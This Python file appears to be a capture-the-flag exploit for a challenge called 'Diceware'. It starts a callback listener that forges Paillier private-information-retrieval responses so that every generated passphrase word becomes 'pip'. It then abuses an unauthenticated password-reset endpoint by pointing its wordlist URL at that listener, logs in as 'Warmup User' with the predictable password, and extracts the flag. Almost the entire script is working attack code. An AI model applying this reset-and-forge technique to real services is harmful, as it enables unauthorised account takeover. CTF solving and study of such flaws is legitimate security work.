#!/usr/bin/env python3
"""CTF Diceware: forge a Paillier PIR word response and reset Warmup User.

The server POSTs a public-key PIR query to a wordlist URL supplied by the user.
We extract the public modulus n and send eight nested Paillier ciphertexts
which decode to the constant UTF-8 word 'pip'. No rate-limited wordlist service
or archived query files are necessary.

Usage:
  python3 -u diceware_callback_warmup.py --selftest
  python3 -u diceware_callback_warmup.py CHALLENGE_HOST --callback http://YOUR_VPN_IP:9099
"""
import argparse
import re
import sys
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

try:
    import requests
except ImportError:
    sys.exit('Install requests: python3 -m pip install requests')

RE_FLAG = re.compile(r'PP\{[^}\r\n]+\}')
PIR_RESPONSE = 'X-Application-Private-Information-Retrieval-Response'
PIR_REQUEST = 'X-Application-Private-Information-Retrieval-Request'


def vi(n):
    out = bytearray()
    while n >= 128:
        out.append((n & 127) | 128)
        n >>= 7
    out.append(n)
    return bytes(out)


def big(i):
    # Rust num-bigint 0.5 postcard serde = Vec<u32>, little endian limbs.
    limbs = []
    while i:
        limbs.append(i & 0xffffffff)
        i >>= 32
    return vi(len(limbs)) + b''.join(vi(x) for x in limbs)


class Decoder:
    def __init__(self, data):
        self.buf = data
        self.pos = 0

    def var(self):
        res = 0
        for shift in range(0, 70, 7):
            if self.pos >= len(self.buf):
                raise ValueError('truncated postcard field')
            val = self.buf[self.pos]
            self.pos += 1
            res |= (val & 127) << shift
            if val < 128:
                return res
        raise ValueError('invalid postcard varint')

    def bigint(self):
        size = self.var()
        if size > 512:
            raise ValueError('unexpected bigint size')
        return sum(self.var() << (32*i) for i in range(size))


def parse_query(data):
    rd = Decoder(data)
    n = rd.bigint()
    sizes = []
    selector_count = rd.var()
    if selector_count != 4:
        raise ValueError(f'expected four selectors, got {selector_count}')
    for _ in range(selector_count):
        count = rd.var()
        if count != 6:
            raise ValueError(f'expected six encrypted die values, got {count}')
        for _ in range(count):
            rd.bigint()
        sizes.append(count)
    if rd.pos != len(data):
        raise ValueError(f'query has {len(data)-rd.pos} trailing bytes')
    if n.bit_length() < 1800 or n.bit_length() > 2200:
        raise ValueError(f'unexpected public modulus size: {n.bit_length()}')
    return n


def fake_response(n, word=b'pip'):
    """Return Response::Ok(Vec<Ciphertext>) decrypting to `word`.

    For Paillier with g=n+1, Enc(m;r=1)=(1+n*m) mod n². Each
    recursive layer encodes a ciphertext as low/high base-n limbs.
    4 selector dimensions => 3 nesting layers => 8 ciphertexts.
    """
    m = int.from_bytes(word, 'little')
    if m >= n:
        raise ValueError('plaintext too large for modulus')
    c = (1 + n*m) % (n*n)
    parts = [c]
    for _ in range(3):
        new_parts = []
        for x in parts:
            new_parts.append((1 + n*(x % n)) % (n*n))
            new_parts.append((1 + n*(x // n)) % (n*n))
        parts = new_parts
    return b'\x00' + vi(len(parts)) + b''.join(big(i) for i in parts)


class PIRHandler(BaseHTTPRequestHandler):
    requests_seen = []
    lock = threading.Lock()

    def do_POST(self):
        try:
            body_size = int(self.headers.get('Content-Length', '0'))
            if body_size <= 0 or body_size > 150000:
                self.send_error(413)
                return
            buf = self.rfile.read(body_size)
            if self.headers.get('Content-Type') != PIR_REQUEST:
                raise ValueError(f'unexpected Content-Type {self.headers.get("Content-Type")!r}')
            n = parse_query(buf)
            result = fake_response(n)
            with self.lock:
                self.requests_seen.append((n, time.time()))
                count = len(self.requests_seen)
            print(f'[+] PIR callback #{count}: query={len(buf)} bytes, n={n.bit_length()} bits, response={len(result)} bytes => pip', flush=True)
            self.send_response(200)
            self.send_header('Content-Type', PIR_RESPONSE)
            self.send_header('Content-Length', str(len(result)))
            self.end_headers()
            self.wfile.write(result)
        except Exception as exc:
            print(f'[-] Bad callback: {exc}',flush=True)
            self.send_error(400, str(exc))

    def do_GET(self):
        self.send_response(200)
        self.send_header('Content-Type','text/plain')
        self.end_headers()
        self.wfile.write(b'Diceware callback listener is running.\n')

    def log_message(self, *_):
        pass


def selftest():
    p, q = 65537, 65539
    n = p*q
    phi = (p-1)*(q-1)
    phi_inv = pow(phi, -1, n)
    response = fake_response(n)
    dec = Decoder(response)
    assert dec.var() == 0
    assert dec.var() == 8
    cts = [dec.bigint() for _ in range(8)]
    assert dec.pos == len(response)

    def pd(c):
        v = pow(c, phi, n*n)
        assert v % n == 1
        return ((v-1)//n*phi_inv) % n

    pts = list(map(pd,cts))
    for _ in range(3):
        pts = [pd(pts[i] + n*pts[i+1]) for i in range(0,len(pts),2)]
    assert len(pts)==1
    assert pts[0].to_bytes((pts[0].bit_length()+7)//8,'little') == b'pip'
    print('[+] Offline nested Paillier decode: PASS (exact word pip)')


def main():
    p=argparse.ArgumentParser()
    p.add_argument('host',nargs='?',help='Challenge host or IP address')
    p.add_argument('--callback',help='HTTP URL reachable from the target container, e.g. http://YOUR_VPN_IP:9099')
    p.add_argument('--listen',default='0.0.0.0')
    p.add_argument('--port',type=int,default=9099)
    p.add_argument('--web-port',type=int,default=8081,help='Password-manager port (default: 8081)')
    p.add_argument('--selftest',action='store_true')
    a=p.parse_args()
    selftest()
    if a.selftest:return 0
    if not a.host:p.error('host is required unless --selftest is used')
    if not a.callback:p.error('--callback is required')
    base=f'http://{a.host}:{a.web_port}'
    PIRHandler.requests_seen=[]
    server=ThreadingHTTPServer((a.listen,a.port),PIRHandler)
    threading.Thread(target=server.serve_forever,daemon=True).start()
    print(f'[+] Listener bound {a.listen}:{a.port}; target will call {a.callback}',flush=True)
    print('[*] Starting unauthenticated Warmup User reset...',flush=True)
    try:
        s=requests.Session()
        before=time.monotonic()
        r=s.post(base+'/reset_password',data={'username':'Warmup User','wordlist':a.callback},
                 timeout=180,allow_redirects=False)
        elapsed=time.monotonic()-before
        count=len(PIRHandler.requests_seen)
        print(f'[*] Reset returned HTTP {r.status_code} in {elapsed:.1f}s; callbacks={count}/6; Location={r.headers.get("Location")}',flush=True)
        if not(300<=r.status_code<400):
            print('[!] Reset response:',r.text[:300].replace('\n',' '),flush=True)
            if count==0:
                print('[-] No *successful* callbacks; check any "Bad callback" errors above before diagnosing connectivity.',flush=True)
            else:
                print('[-] Callback reached; inspect how many complete PIR rounds were received.',flush=True)
            return 2
        if count != 6:
            print('[!] Expected six callbacks; received',count,flush=True)
        password='pip pip pip pip pip pip'
        print('[+] Attempting login with',repr(password),flush=True)
        login=s.post(base+'/login',data={'username':'Warmup User','password':password},timeout=20)
        print('[*] Login status:',login.status_code,'final URL:',login.url,flush=True)
        flags=RE_FLAG.findall(login.text)
        if flags:
            for flag in flags:print('[WARMUP FLAG]',flag,flush=True)
            return 0
        print('[-] No flag in the response:',re.sub(r'\s+',' ',login.text[:700]),flush=True)
        return 3
    except requests.RequestException as exc:
        print('[ERROR] Network request failed:',exc,flush=True)
        return 4
    finally:
        server.shutdown()
        server.server_close()


if __name__=='__main__':
    sys.exit(main())
